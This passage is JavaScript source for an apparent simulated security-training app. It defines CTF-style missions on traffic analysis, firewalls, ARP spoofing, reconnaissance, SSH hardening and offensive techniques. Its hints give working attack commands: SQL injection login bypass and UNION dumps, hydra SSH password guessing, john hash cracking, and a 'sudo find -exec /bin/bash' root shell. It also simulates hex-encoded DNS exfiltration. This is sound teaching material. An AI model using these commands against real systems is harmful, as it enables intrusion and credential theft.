      { do: "Count how many connections each address **starts**. Which address stands out?", hint: `tcpdump -n -r dmz.pcap 'tcp[tcpflags] == tcp-syn' | awk '{print $3}' | cut -d. -f1-4 | sort | uniq -c | sort -rn   The $3 column is the sender, and cut drops the port.`, ask: { accept() {
        return this._bad;
      }, why: "Dozens of connection attempts, while the customers made a few each.", nope: "It is the address with the highest count." } },
      { do: "Look at which ports it tried. How many **different ports** did it send a SYN to?", hint: `tcpdump -n -r dmz.pcap 'src host ADDRESS and tcp[tcpflags] == tcp-syn' | awk '{print $5}' | sort -u | wc -l   The $5 column is the receiver with its port.`, ask: { accept() {
        return String(this._n);
      }, why: "Nobody needs that many different services within half a second.", nope: "Count each port once: sort -u removes repeats, and wc -l counts lines." } },
      { do: "A port that is **open** answers with SYN-ACK. Three ports did. Besides 22 and 80, which one?", hint: `tcpdump -n -r dmz.pcap 'dst host ADDRESS and tcp[tcpflags] == (tcp-syn|tcp-ack)'   The port is the last number before the > sign.`, ask: { accept() {
        return String(this._door);
      }, why: "That is the door the scan was looking for.", nope: "Find the SYN-ACK packets the server sent to the scanner. The sender column ends with the port." } },
      { do: "After the scan, the attacker came back to that port. What did they ask for? Give the full **path** of the file they downloaded.", hint: `tshark -r dmz.pcap -Y 'http.request && ip.src == ADDRESS' -T fields -e http.request.method -e http.request.uri`, ask: { accept: ["/export/users.sql", "users.sql", "GET /export/users.sql"], why: "A backup page without a login, on a port nobody was watching.", nope: "List the web requests that came from that address. One of them is a file." } },
      submitStep("See what the server handed over. Read the contents of that conversation and submit the flag inside the file.", `tcpdump -n -A -r dmz.pcap 'src port PORT and dst host ADDRESS'   with the open port and the attacker's address`)
    ]
  }, {
    id: "pkt-beacon",
    track: "Traffic Analysis",
    level: 4,
    time: 22,
    title: "Catch malware phoning home",
    brief: `Malware needs orders. An infected machine contacts its controller again and again to ask "anything new?" That is a **beacon**. It is small, often encrypted, and hides in ordinary traffic.

You cannot read it, but you can recognise its **rhythm**. People click at random moments. Programs run like clockwork.

Stolen data often leaves through **DNS**, because almost every network lets DNS out. The malware cuts the data into pieces and asks for names like \`PIECE.evil.test\`. The attacker owns that domain, so every question lands with them.

The capture is \`office.pcap\`. The office machines are \`10.60.0.x\`.`,
    build(w) {
      const flag = this._flag = flagFor("beacon");
      attacker(w);
      const sick = this._sick = `10.60.0.${rand(20, 80)}`, c22 = this._c2 = `203.0.113.${rand(30, 220)}`, gap = this._gap = pick([30, 45, 60, 90]), dom = this._dom = pick(["skyloft.test", "cloudpaw.test", "fastbyte.test"]);
      const cap = new Capture(T0()), ns = "10.60.0.1";
      const pcs = [101, 112, 123, 134].map((n) => `10.60.0.${n}`).concat(sick);
      const sites = [["news.example", "198.51.100.61"], ["video.example", "198.51.100.62"], ["mail.example", "198.51.100.63"], ["docs.example", "198.51.100.64"]];
      const total = gap * 14 * 1e3;
      for (let i = 0; i < 46; i++) {
        const t2 = rand(0, total), s2 = pick(sites), c3 = pick(pcs);
        cap.dns(t2, c3, ns, s2[0], s2[1]);
        cap.tls(t2 + 40, c3, s2[1], sport(), s2[0], [rand(300, 900), rand(900, 1400), rand(200, 900), 1400]);
      }
      for (let i = 0; i < 14; i++) cap.tls(3e3 + i * gap * 1e3, sick, c22, sport(), "cdn-telemetry.example", [96, 64]);
      const hex = [...`${flag}
`].map((q) => q.charCodeAt(0).toString(16).padStart(2, "0")).join("").match(/.{1,10}/g);
      hex.forEach((q, i) => cap.dns(gap * 5e3 + i * 1700, sick, ns, `${q}.${i}.sync.${dom}`, "203.0.113.9", "A"));
      save(w, "/home/learner/office.pcap", cap);
      return START;
    },
    steps: [
      { do: "Get an overview first: who talks to whom?", hint: "tshark -r office.pcap -q -z conv,ip", check: (p) => p.out(/Conversation/, /tshark.*conv/) },
      { do: "The `198.51.100.x` addresses are well-known sites that everybody uses. One outside address is contacted by **only one** machine. What is that **outside** address?", hint: `tcpdump -n -r office.pcap 'tcp[tcpflags] == tcp-syn and not dst net 198.51.100.0/24'   Read the receiver, without the port.`, ask: { accept() {
        return this._c2;
      }, why: "One machine, one unknown address, many small connections. That is worth a closer look.", nope: "Leave out the 10.60.0.x and 198.51.100.x addresses. One is left that is used for connections on port 443." } },
      { do: "Look at the rhythm. The option `-ttt` shows the time since the previous packet. How many **seconds** are between two connections to that address?", hint: `tcpdump -ttt -n -r office.pcap 'dst host ADDRESS and tcp[tcpflags] == tcp-syn'   The time is hours:minutes:seconds.`, ask: { accept() {
        return [String(this._gap), `${this._gap}s`, `${this._gap} seconds`, `${this._gap} sec`];
      }, why: "No person clicks exactly that often, fourteen times in a row. This is a program.", nope: "Read the time on every line after the first, and turn minutes into seconds." } },
      { do: "Which **office machine** is infected?", hint: "It is the sender in the output of your last command, without the port.", ask: { accept() {
        return this._sick;
      }, why: "In real life, you would now cut it off from the network.", nope: "It is the 10.60.0.x address that contacts the unknown address." } },
      { do: "Now look at the DNS questions from that machine. Most are ordinary, but a group of them has long, strange beginnings. Which **domain** (the last two parts) do they all end in?", hint: `tshark -r office.pcap -Y 'dns.flags.response == 0 && ip.src == ADDRESS' -T fields -e dns.qry.name`, ask: { accept() {
        return [this._dom, `sync.${this._dom}`];
      }, why: "The strange beginnings are pieces of stolen data.", nope: "Look at the long names and take the last two parts, like something.test" } },
      submitStep("Put the pieces back together. They are written in **hex**, two characters per letter. Join the first part of every name, decode it, and submit the flag.", `tshark -r office.pcap -Y 'dns.flags.response == 0 && dns.qry.name contains "sync"' -T fields -e dns.qry.name | cut -d. -f1 | tr -d '\\n' | xxd -r -p`)
    ]
  }];

  // src/missions/packs/netdefense.js
  var KEY2 = { keys: ["KEY-learner"], groups: ["sudo", "adm"] };
  var check2 = "Run labcheck. It lists anything that is still open, and gives you the flag when all is well. Then submit it.";
  var web2 = (text) => ({ name: "nginx", site: new PageSite({ "/": `<h1>${text}</h1>
` }) });
  var db = { name: "postgres", product: "PostgreSQL", version: "15.6", port: 5432, banner: "PostgreSQL 15.6\n" };
  var NETDEFENSE = [{
    id: "nd-firewall",
    track: "Network Defense",
    level: 2,
    time: 16,
    title: "Let in only who needs to come in",
    brief: `A **firewall** is a doorman with a list. For every new connection it reads its rules **from top to bottom**, and the **first** rule that fits decides. If none fits, the default applies.

Two mistakes happen all the time: a rule that lets in **everybody** where one machine would do, and a good rule placed **below** a bad one, where it is never reached.

The database server **db01** (\`10.10.10.40\`) makes both. Only the web server **web01** (\`10.10.10.20\`) needs the database on port 5432. Only the admin network \`10.10.14.0/24\`, where you are, needs SSH.

You can log in with \`ssh ops@db01\`.`,
    build(w) {
      this._flag = flagFor("least-access");
      attacker(w);
      w.addHost({ name: "web01", ip: "10.10.10.20", dns: ["shop.tayri.lab"], role: "Web server", services: [web2("Tayri Gear"), { name: "ssh" }] });
      const h2 = w.addHost({ name: "db01", ip: "10.10.10.40", dns: ["db.tayri.lab"], role: "Database", users: { ops: KEY2 }, sudoers: ["ops ALL=(ALL) NOPASSWD: ALL"], services: [{ name: "ssh" }, db] });
      Object.assign(h2.fw, { on: true, def: "deny", touched: true, rules: [{ act: "allow", port: "22", from: "any" }, { act: "allow", port: "5432", from: "any" }] });
      return START;
    },
    audit(w) {
      const d = "10.10.10.40", s2 = (h2, p) => w.reach(w.hosts[h2], d, p).state;
      return [[w.hosts.db01.fw.on && w.hosts.db01.fw.def === "deny", "the firewall is on and denies by default"], [s2("web01", 5432) === "open", "web01 can reach the database, so the shop works"], [s2("tayri", 5432) !== "open", "your machine cannot reach the database"], [!w.hosts.db01.fwAllows("198.51.100.14", 5432), "outside addresses cannot reach the database"], [s2("tayri", 22) === "open", "you can still log in from the admin network"], [s2("web01", 22) !== "open" && !w.hosts.db01.fwAllows("198.51.100.14", 22), "nobody else can reach SSH"]];
    },
    steps: [
      { do: "See it from the outside first. Your machine has no business with the database. Can you reach it anyway?", hint: "nmap -p 22,5432 db01", check: (p) => p.out(/5432\/tcp\s+open/, /nmap/) || p.out(/5432.*open/, /nc /) },
      { do: "Log in to db01 and list the firewall rules. Which **rule number** opens the database to everybody?", hint: "ssh ops@db01   then   sudo ufw status numbered", ask: { accept: ["2", "[2]", "rule 2"], why: '"Anywhere" in the From column means every address in the world.', nope: "Find the line for 5432 and read the number in brackets." } },
      { do: "First the tempting fix: add a rule that denies your admin network. Read the note that ufw prints.", hint: "sudo ufw deny from 10.10.14.0/24 to any port 5432", check: (p) => p.out(/matches first|no effect/, /ufw deny/) },
      { do: "The new rule is never reached, because rule 2 says yes first. Do it properly: delete the rule that lets everybody in, and allow **only web01** to use port 5432.", hint: "sudo ufw delete 2   then   sudo ufw allow from 10.10.10.20 to any port 5432", check: (p) => p._mission.audit(p.w).slice(1, 4).every((r) => r[0]) },
      { do: "Do the same for SSH: allow port 22 only from `10.10.14.0/24`. Add the new rule **before** you delete the old one, or you lock yourself out.", hint: "sudo ufw allow from 10.10.14.0/24 to any port 22   then   sudo ufw delete allow 22", check: (p) => p._mission.audit(p.w).slice(4).every((r) => r[0]) },
      submitStep("Check the result from every side, and submit the flag.", check2)
    ]
  }, {
    id: "nd-segment",
    track: "Network Defense",
    level: 3,
    time: 20,
    title: "Separate the guests from the servers",
    brief: `In a **flat** network, everything can reach everything. One infected guest laptop, and the attacker is standing next to your database.

**Segmentation** splits the network into zones, and the router between them decides what may cross. This office has three:

- office \`10.30.10.0/24\` (you are \`10.30.10.5\`)
- servers \`10.30.20.0/24\`, with **erp** at .10 and **db** at .20
- guest Wi-Fi \`10.30.30.0/24\`

Right now the router passes everything. The rules should be:

- the office may open the erp web page, port 80
- your own machine may use SSH, port 22, to anywhere
- nothing else crosses

The router is \`ssh netadmin@router\`, and a guest laptop for testing is \`ssh guest@laptop\`. On a router, \`ufw route\` controls traffic that passes **through** it.`,
    build(w) {
      this._flag = flagFor("segmented");
      w.routed = true;
      attacker(w, { ip: "10.30.10.5", gw: "10.30.10.1" });
      const r = w.addHost({ name: "router", ips: ["10.30.10.1", "10.30.20.1", "10.30.30.1"], role: "Router", forward: true, users: { netadmin: KEY2 }, sudoers: ["netadmin ALL=(ALL) NOPASSWD: ALL"], services: [{ name: "ssh" }] });
      Object.assign(r.fw, { on: true, def: "allow", touched: true, rdef: "allow" });
      w.addHost({ name: "desk01", ip: "10.30.10.21", gw: "10.30.10.1", role: "Office computer" });
      w.addHost({ name: "erp", ip: "10.30.20.10", gw: "10.30.20.1", role: "Office software", services: [web2("ERP"), { name: "ssh" }] });
      w.addHost({ name: "db", ip: "10.30.20.20", gw: "10.30.20.1", role: "Database", services: [db, { name: "ssh" }] });
      w.addHost({ name: "laptop", ip: "10.30.30.50", gw: "10.30.30.1", role: "Guest laptop", users: { guest: { keys: ["KEY-learner"] } }, services: [{ name: "ssh" }] });
      return START;
    },
    audit(w) {
      const s2 = (h2, ip, p) => w.reach(w.hosts[h2], ip, p).state === "open";
      return [[s2("desk01", "10.30.20.10", 80), "the office can open the erp page"], [!s2("laptop", "10.30.20.10", 80) && !s2("laptop", "10.30.20.20", 5432) && !s2("laptop", "10.30.20.20", 22), "guests cannot reach any server"], [!s2("desk01", "10.30.20.20", 5432) && !s2("desk01", "10.30.20.10", 22), "office computers reach nothing on the servers except the erp page"], [s2("tayri", "10.30.20.20", 22) && s2("tayri", "10.30.30.50", 22), "your machine can use SSH to the servers and the laptop"], [s2("erp", "10.30.20.20", 5432), "erp can still use its database"]];
    },
    steps: [
      { do: "See the problem through a guest's eyes. Log in to the guest laptop and try the database port.", hint: "ssh guest@laptop   then   nc -zv db 5432   and   exit", check: (p) => p.cmds.some((c3) => c3.host === "laptop" && /5432.*open/.test(c3.out)) },
      { do: "Log in to the router and look at the default for traffic that passes through. It is the word before **(routed)**. What is it?", hint: "exit the laptop first, then   ssh netadmin@router   and   sudo ufw status", ask: { accept: "allow", why: "Everything that no rule mentions gets through. It should be the other way round.", nope: 'Read the "Default:" line of sudo ufw status.' } },
      { do: "Write the exceptions first, so nobody is cut off. Let the **office network** reach the erp page, port 80.", hint: "sudo ufw route allow from 10.30.10.0/24 to 10.30.20.10 port 80", check: (p) => p.host("router").fw.froutes.some((r) => r.act === "allow" && r.from === "10.30.10.0/24" && /^10\.30\.20\.10(\/32)?$/.test(r.to) && r.port === "80") },
      { do: "Let **your own machine** use SSH to anywhere.", hint: "sudo ufw route allow from 10.30.10.5 to any port 22", check: (p) => p.host("router").fw.froutes.some((r) => r.act === "allow" && /^10\.30\.10\.5(\/32)?$/.test(r.from) && r.port === "22") },
      { do: "Now close everything else.", hint: "sudo ufw default deny routed", check: (p) => p.host("router").fw.rdef === "deny" && p.host("router").fw.on },
      { do: "Be the guest once more and try the database again. Use nc and not ping: ufw lets ping through on purpose.", hint: "exit   then   ssh guest@laptop   then   nc -zv db 5432", check: (p) => p.cmds.some((c3) => c3.host === "laptop" && /5432.*timed out/.test(c3.out)) },
      submitStep("Check all zones at once, and submit the flag. Note that erp still reaches its database: they are in the same zone, so that traffic never passes the router.", check2)
    ]
  }, {
    id: "nd-arp",
    track: "Network Defense",
    level: 4,
    time: 18,
    title: "Unmask the machine in the middle",
    brief: `On your own street, machines find each other with **ARP**: "Who has 10.40.0.1?" Whoever answers is believed. Nobody checks.

An attacker can use that. Their machine keeps announcing "10.40.0.1? That is me!", and your computer starts handing it all your traffic. It quietly passes everything on, so nothing seems broken, while it reads along. This is **ARP spoofing**, a classic **man-in-the-middle** attack.

Your connection feels a little slow today. Your gateway should be \`10.40.0.1\`. A list of the office equipment is in \`inventory.csv\`.`,
    build(w) {
      this._flag = flagFor("no-middleman");
      w.routed = true;
      const n = rand(60, 200), ip = this._bad = `10.40.0.${n}`;
      attacker(w, { ip: "10.40.0.21", gw: "10.40.0.1" });
      const gw = w.addHost({ name: "gateway", ips: ["10.40.0.1", "198.51.100.1"], role: "Router", forward: true }), cam = w.addHost({ name: "kiosk", ip, gw: "10.40.0.1", forward: true, role: "Lobby kiosk" }), f2 = w.addHost({ name: "files", ip: "10.40.0.30", gw: "10.40.0.1", role: "File server", services: [web2("Files")] });
      w.addHost({ name: "portal", ip: "198.51.100.10", gw: "198.51.100.1", dns: ["portal.tayri.lab"], role: "Web server", services: [web2("Portal")] });
      this._mac = gw.nics[0].mac;
      this._evil = cam.nics[0].mac;
      w.spoof = { by: "kiosk", seg: "10.40.0", ips: ["10.40.0.1"] };
      w.hosts.tayri.fs.put("/home/learner/inventory.csv", `device,ip,mac
gateway,10.40.0.1,${this._mac}
files,10.40.0.30,${f2.nics[0].mac}
kiosk,${ip},${this._evil}
`, { owner: "learner" });
      w.every(3500, () => w.pkt({ src: ip, dst: "10.40.0.21", proto: "ARP", info: `Reply 10.40.0.1 is-at ${this._evil}` }));
      return START;
    },
    audit(w) {
      const t2 = w.trip(w.hosts.tayri, "198.51.100.10", 80);
      return [[t2.ok, "your machine still reaches the outside"], [!t2.hops.some((h2) => h2.host.name === "kiosk"), "your traffic no longer passes through the stranger"], [!!w.hosts.tayri.arp["10.40.0.1"]?.perm && w.hosts.tayri.arp["10.40.0.1"].mac === this._mac, "the real gateway address is pinned, so new lies are ignored"]];
    },
    steps: [
      { do: "Trace the way to `portal.tayri.lab`. The first hop should be your gateway, but something else is there. What is the **IP address** of that first hop?", hint: "traceroute portal.tayri.lab", ask: { accept() {
        return this._bad;
      }, why: "Everything you send passes through that machine first.", nope: "It is the address in brackets on line 1." } },
      { do: "Contact both the gateway and that stranger once, then look at the MAC addresses your machine remembers. Two IP addresses share **one MAC address**. Which MAC is it?", hint: "ping -c 1 10.40.0.1   and   ping -c 1 STRANGER   then   ip neigh", ask: { accept() {
        return this._evil;
      }, why: "One network card is claiming to be two machines. That is the fingerprint of ARP spoofing.", nope: "Run ip neigh and find the lladdr value that appears twice." } },
      { do: "Catch it lying. Watch the ARP packets for a few seconds: the stranger keeps claiming to be your gateway.", hint: "sudo tcpdump -n -c 2 arp", check: (p) => p.out(/Reply 10\.40\.0\.1 is-at/, /tcpdump/) },
      { do: "Look up the **real** MAC address of the gateway in the equipment list.", hint: "cat inventory.csv", ask: { accept() {
        return this._mac;
      }, why: "That is not what your machine was told.", nope: 'It is the last value on the "gateway" line.' } },
      { do: "Pin the right answer, so your machine stops asking and stops believing lies: a **permanent** entry for 10.40.0.1.", hint: "sudo ip neigh replace 10.40.0.1 lladdr REAL-MAC dev eth0 nud permanent", check: (p) => {
        const a = p.host("tayri").arp["10.40.0.1"];
        return !!a?.perm && a.mac === p._mission._mac;
      } },
      { do: "Trace the way once more. The stranger should be gone.", hint: "traceroute portal.tayri.lab", check: (p) => p.out(/\n 1  gateway/, /traceroute|tracepath/) },
      submitStep("Check the result and submit the flag. On a large network, the switches do this job for everybody; the feature is called Dynamic ARP Inspection.", check2)
    ]
  }];

  // src/missions/missions.js
  var MISSIONS = [];
  var add = (m2) => {
    MISSIONS.push(m2);
    return m2;
  };
  add({
    id: "term-1",
    track: "Foundations",
    level: 1,
    time: 8,
    title: "Find your way around the shell",
    brief: `Every tool in this app runs from a terminal, so start here. You are **learner** on your own TAyriBox machine. Nothing you do on this network touches a real computer.

You will move between folders, read files, and follow a trail of clues to a flag. A **flag** looks like \`FLAG{...}\`; you hand it in with \`submit\`.`,
    build(w) {
      const flag = this._flag = flagFor("first-steps");
      attacker(w, { files: {
        "/home/learner/welcome.txt": { c: `Welcome to TAyriBox.

Step around with cd and ls. Read files with cat.
There is a note for you in the /home/learner/notes folder.
`, owner: "learner" },
        "/home/learner/notes/day1.md": { c: `# Day 1
The part of the flag you need is kept in a hidden file.
Hidden files start with a dot. Try:  ls -la ~
`, owner: "learner" },
        "/home/learner/.secret": { c: `Nice, you found it.
The flag is: ${flag}
Hand it in with:  submit ${flag}
`, owner: "learner" }
      } });
      return { entry: { host: "tayri", user: "learner" } };
    },
    steps: [
      { do: "Print your current folder, then list what is in it.", hint: "pwd shows where you are. ls lists files.", check: (p) => p.ran(/\bpwd\b/) && p.ran(/\bls\b/) },
      { do: "Read welcome.txt.", hint: "cat welcome.txt", check: (p) => p.out(/Welcome to TAyriBox/, /cat/) },
      { do: "Go into the notes folder and read day1.md.", hint: "cd notes, then cat day1.md", check: (p) => p.out(/hidden file/, /cat/) },
      { do: "List hidden files in your home folder and read the hidden one.", hint: "ls -la ~ shows dotfiles. Then cat ~/.secret", check: (p) => p.out(/the flag is/i, /cat|less|more/) },
      { do: "Submit the flag.", hint: "submit FLAG{...}", check: (p) => p.flag(void 0) || p.flags.size > 0 }
    ]
  });
  add({
    id: "term-2",
    track: "Foundations",
    level: 1,
    time: 10,
    title: "Search and sort text like a pro",
    brief: `Security work is mostly reading text: logs, config files, lists. Three tools do most of it:

- **grep** keeps only the lines that match
- **cut / awk** pull out columns
- **sort | uniq -c** counts how often something repeats

A web server log is waiting for you. Find out who hit it hardest.`,
    build(w) {
      const flag = this._flag = flagFor("log-reading");
      const ips = ["198.51.100.14", "198.51.100.27", "203.0.113.66", "198.51.100.14", "203.0.113.66", "203.0.113.66", "198.51.100.63", "203.0.113.66", "203.0.113.66", "198.51.100.14"];
      const log = ips.map((ip, i) => `${ip} - - [25/Dec/2026:10:${String(10 + i).padStart(2, "0")}:00 +0000] "GET /products HTTP/1.1" 200 812`).join("\n") + "\n" + `203.0.113.66 - - [25/Dec/2026:10:30:00 +0000] "GET /admin HTTP/1.1" 403 20
`.repeat(14);
      attacker(w, { files: {
        "/home/learner/access.log": { c: log, owner: "learner" },
        "/home/learner/HINT.txt": { c: `The flag is ${flag}
But first: which single IP address made the most requests?
Try:  awk '{print $1}' access.log | sort | uniq -c | sort -rn
`, owner: "learner" }
      } });
      return { entry: { host: "tayri", user: "learner" } };
    },
    steps: [
      { do: "Count how many lines are in access.log.", hint: "wc -l access.log", check: (p) => p.ran(/wc .*access\.log/) },
      { do: "Show only the lines where someone was blocked with a 403.", hint: 'grep " 403 " access.log', check: (p) => p.out(/403/, /grep/) },
      { do: "List every IP address that appears, with a count, busiest first.", hint: "awk '{print $1}' access.log | sort | uniq -c | sort -rn", check: (p) => p.out(/\d+\s+203\.0\.113\.66/, /uniq|sort/) },
      { do: "Read HINT.txt and submit the flag.", hint: "cat HINT.txt, then submit FLAG{...}", check: (p) => p.flags.size > 0 }
    ]
  });
  add({
    id: "recon-1",
    track: "Attack",
    level: 2,
    time: 12,
    title: "Map a network you were handed",
    brief: `A client gives you one address range and says "tell us what is exposed." This is **reconnaissance**: before you touch anything, you find out what is there.

You will use **nmap** to find live hosts, then their open ports, then the software on each port. The scope is \`10.10.10.0/24\` only.`,
    build(w) {
      const flag = this._flag = flagFor("recon");
      attacker(w);
      shopHost(w, { name: "web01", ips: ["10.10.10.20"], dns: ["shop.tayri.lab"], site: { comment: `scope note: the only flag here is ${flag}`, secret: flag } });
      w.addHost({ name: "files01", ips: ["10.10.10.30"], dns: ["files.tayri.lab"], role: "File server", services: [{ name: "ssh" }, { name: "smb", port: 445, product: "Samba", version: "4.17.12", banner: "Samba smbd 4.17.12\n" }], users: { mira: { pass: strong() } } });
      w.addHost({ name: "db01", ips: ["10.10.10.40"], role: "Database", services: [{ name: "ssh" }, { name: "mysql", port: 3306, product: "MySQL", version: "8.0.35", bind: "127.0.0.1" }] });
      return { entry: { host: "tayri", user: "learner" } };
    },
    steps: [
      { do: "Find every live host in 10.10.10.0/24 (a ping sweep, no port scan yet).", hint: "nmap -sn 10.10.10.0/24", check: (p) => p.okRan(/nmap .*-sn .*10\.10\.10\.0\/24/) && p.out(/10\.10\.10\.30/) },
      { do: "Scan web01 (10.10.10.20) and identify the software and version on each open port.", hint: "nmap -sV 10.10.10.20", check: (p) => p.out(/80\/tcp\s+open[\s\S]*nginx/, /nmap/) && p.out(/OpenSSH/, /nmap/) },
      { do: "The database on db01 has MySQL, but is it reachable from outside? Scan port 3306 on 10.10.10.40.", hint: "nmap -p 3306 10.10.10.40 \u2014 a service bound to 127.0.0.1 shows closed from the network.", check: (p) => p.out(/3306\/tcp\s+(closed|filtered)/, /nmap/) },
      { do: "The web shop left a note in its home page source. Fetch the page and read the HTML comment, then submit the flag.", hint: "curl -s http://10.10.10.20/ and look for a line starting with <!--", check: (p) => p.flags.size > 0 }
    ]
  });
  add({
    id: "web-sqli",
    track: "Attack",
    level: 3,
    time: 18,
    title: "Break a login with SQL injection",
    brief: `The Tayri Gear shop builds its database queries by gluing your input straight into the text. That is the classic mistake behind **SQL injection**.

You will first make the app show you its query by breaking it, then log in as the admin without a password, then read the whole user table. Everything happens against the simulated shop at \`shop.tayri.lab\`.`,
    build(w) {
      const flag = this._flag = flagFor("sqli");
      attacker(w);
      this._admin = "autumn" + pick(["2024", "2025"]);
      shopHost(w, { site: { users: [{ name: "admin", pass: this._admin, role: "admin" }, { name: "nora", pass: weak(), role: "customer" }], secret: `Admin area unlocked. ${flag}` } });
      customers(w);
      return { entry: { host: "tayri", user: "learner" } };
    },
    steps: [
      { do: "Visit the products page with a category, then add a single quote to the category to break the query. Get the app to print a SQL error.", hint: `curl -s "http://shop.tayri.lab/products?category=bags'"`, check: (p) => p.out(/SQL error/, /curl/) },
      { do: "Log in as admin without knowing the password. Send user=  admin' -- -  and any password.", hint: `curl -s -i -d "user=admin' -- -&pass=x" http://shop.tayri.lab/login  \u2014 the -- comments out the password check. A 302 redirect means it worked.`, check: (p) => p.out(/Location: \/admin|^HTTP.*302/m, /login/) },
      { do: "Dump every user name and password hash through the products page using UNION SELECT.", hint: `curl -s "http://shop.tayri.lab/products?category=x' UNION SELECT name,password,role FROM users -- -"`, check: (p) => p.out(/[a-f0-9]{32}/, /UNION SELECT/i) },
      { do: "Crack the admin hash you found (it is MD5) with john and the common wordlist.", hint: 'Save the hash to a file: echo "admin:THEHASH" > h.txt  then  john --format=raw-md5 --wordlist=/usr/share/wordlists/common.txt h.txt', check: (p) => p.out(new RegExp(p._mission?._admin || "autumn"), /john|hashcat/) || p.w.data._cracked },
      { do: "Log into the admin area properly with the cracked password and read the flag, then submit it.", hint: `curl to /login with the real password, keep the session cookie, then curl /admin with -b "session=..."`, check: (p) => p.flags.size > 0 }
    ]
  });
  add({
    id: "creds-1",
    track: "Attack",
    level: 3,
    time: 16,
    title: "From a weak password to a shell",
    brief: `People reuse weak passwords. You found a user name, **deploy**, on the web server. Now you will guess the password with **hydra**, log in over SSH, and look around.

This mission also shows the defender's side of the same event: your guessing will light up the logs. Watch how loud you are.`,
    build(w) {
      const flag = this._flag = flagFor("ssh-foothold");
      attacker(w);
      const h2 = shopHost(w, {
        users: { deploy: { pass: "dragon2025", groups: ["sudo"], gecos: "Deploy user" } },
        files: { "/home/deploy/user.txt": { c: `${flag}
`, owner: "deploy" }, "/home/deploy/notes.txt": { c: "reminder: rotate my password, it is far too simple\n", owner: "deploy" } }
      });
      detectors(w);
      customers(w);
      return { entry: { host: "tayri", user: "learner" } };
    },
    steps: [
      { do: "Confirm SSH is open on the shop host.", hint: "nmap -p 22 shop.tayri.lab", check: (p) => p.out(/22\/tcp\s+open/, /nmap/) },
      { do: 'Guess the password for the user "deploy" over SSH with hydra and the common wordlist.', hint: "hydra -l deploy -P /usr/share/wordlists/common.txt ssh://shop.tayri.lab", check: (p) => p.out(/login:\s*deploy\s+password:/, /hydra/) },
      { do: "Log in over SSH as deploy with the password you found.", hint: "ssh deploy@shop.tayri.lab \u2014 type the password when asked.", check: (p) => p.asUser("deploy", /./) && p.cmds.some((c3) => c3.now?.host === "web01") },
      { do: "Read user.txt in the deploy home folder and submit the flag.", hint: "cat ~/user.txt once you are logged in", check: (p) => p.flags.size > 0 }
    ]
  });
  add({
    id: "privesc-1",
    track: "Attack",
    level: 4,
    time: 16,
    title: "Become root with a sudo mistake",
    brief: `You have a shell as **deploy** on the web server. A normal user, for now. **Privilege escalation** is turning that into full control.

Administrators often grant sudo too broadly. You will read what deploy is allowed to run as root, spot the mistake, and use it to become root and read the final flag.`,
    build(w) {
      const flag = this._flag = flagFor("root");
      attacker(w);
      shopHost(w, {
        users: { deploy: { pass: "dragon2025", gecos: "Deploy" } },
        sudoers: ["deploy ALL=(ALL) NOPASSWD: /usr/bin/find"],
        files: { "/root/root.txt": { c: `${flag}
Great work. find can run any command with -exec, so "sudo find" as root is "root shell".
`, owner: "root", mode: 384 } }
      });
      return { entry: { host: "tayri", user: "learner" }, autorun: "ssh deploy@shop.tayri.lab", autoAnswers: ["dragon2025"] };
    },
    steps: [
      { do: "You are deploy on web01. List what you are allowed to run with sudo.", hint: "sudo -l", check: (p) => p.onHost("web01", /sudo -l/) && p.out(/NOPASSWD.*find/, /sudo -l/) },
      { do: "deploy can run find as root. find can launch any program with -exec. Use it to get a root shell.", hint: "sudo find . -maxdepth 0 -exec /bin/bash -p \\;", check: (p) => p.cmds.some((c3) => c3.now?.host === "web01" && c3.now?.user === "root") || p.events(/uid change/, { host: "web01" }) },
      { do: "As root, read /root/root.txt and submit the flag.", hint: "cat /root/root.txt", check: (p) => p.flags.size > 0 }
    ]
  });
  add({
    id: "def-harden",
    track: "Defense",
    level: 2,
    time: 16,
    title: "Lock down an SSH server",
    brief: `You are **ops** on a freshly built server. Right now it lets anyone try to log in as root with a password, and the firewall is off. Your job is to harden it before it goes live.

You will turn off root SSH login, require keys instead of passwords, turn on the firewall allowing only SSH and HTTPS, and restart the service. A checker on the host verifies each change.`,
    build(w) {
      const flag = this._flag = flagFor("hardened");
      soc(w);
      w.addHost({
        name: "web01",
        ips: ["10.10.10.20", "10.10.20.20"],
        dns: ["shop.tayri.lab"],
        users: { ...opsUser },
        sudoers: opsSudo,
        services: [{ name: "ssh", root: "yes", passwords: "yes" }, { name: "nginx" }],
        files: { "/root/REWARD.txt": { c: `When ssh is key-only, root login is off, and ufw allows only 22 and 443, this flag is yours: ${flag}
`, owner: "root", mode: 384 } }
      });
      return { entry: { host: "soc", user: "analyst" }, autorun: "ssh ops@web01" };
    },
    steps: [
      { do: "Log into web01 as ops from your console. Read the current SSH settings.", hint: "ssh ops@web01, then: sudo cat /etc/ssh/sshd_config", check: (p) => p.onHost("web01", /sshd_config/) },
      { do: "Turn off root login over SSH (set PermitRootLogin to no).", hint: `sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config`, check: (p) => p.conf("web01", "permitrootlogin") === "no" },
      { do: "Require SSH keys: turn PasswordAuthentication off.", hint: `sudo sed -i 's/^PasswordAuthentication yes/PasswordAuthentication no/' /etc/ssh/sshd_config`, check: (p) => p.conf("web01", "passwordauthentication") === "no" },
      { do: "Restart SSH so the changes take effect.", hint: "sudo systemctl restart ssh", check: (p) => p.onHost("web01", /systemctl restart ssh|service ssh restart/) },
      { do: "Set the firewall to deny incoming by default, then allow only 22 and 443, and enable it.", hint: "sudo ufw default deny incoming; sudo ufw allow 22; sudo ufw allow 443; sudo ufw enable", check: (p) => {
        const h2 = p.host("web01");
        return h2?.fw.on && h2.fw.def === "deny" && h2.fw.rules.some((r) => r.port === "22" && r.act === "allow") && h2.fw.rules.some((r) => r.port === "443" && r.act === "allow");
      } },
      { do: "The host writes the flag once it is hardened. Read /root/REWARD.txt and submit it.", hint: "sudo cat /root/REWARD.txt", check: (p) => p.flags.size > 0 }
    ],
    verify(w) {
      const h2 = w.hosts.web01;
      if (h2?.fw.on && h2.fw.def === "deny" && h2.sshConf?.permitrootlogin === "no" && h2.sshConf?.passwordauthentication === "no" && h2.fw.rules.some((r) => r.port === "22") && h2.fw.rules.some((r) => r.port === "443")) {
        if (!h2.fs.get("/root/REWARD.txt").unlocked) h2.fs.get("/root/REWARD.txt").unlocked = true;
      }
    }
  });
  add({
    id: "def-hunt",
    track: "Defense",
    level: 3,
    time: 18,
    title: "Hunt an attacker in the logs",
    brief: `An alert says something is off on the web server. You have the full logs in your **SOC console** and a search language to sift them.

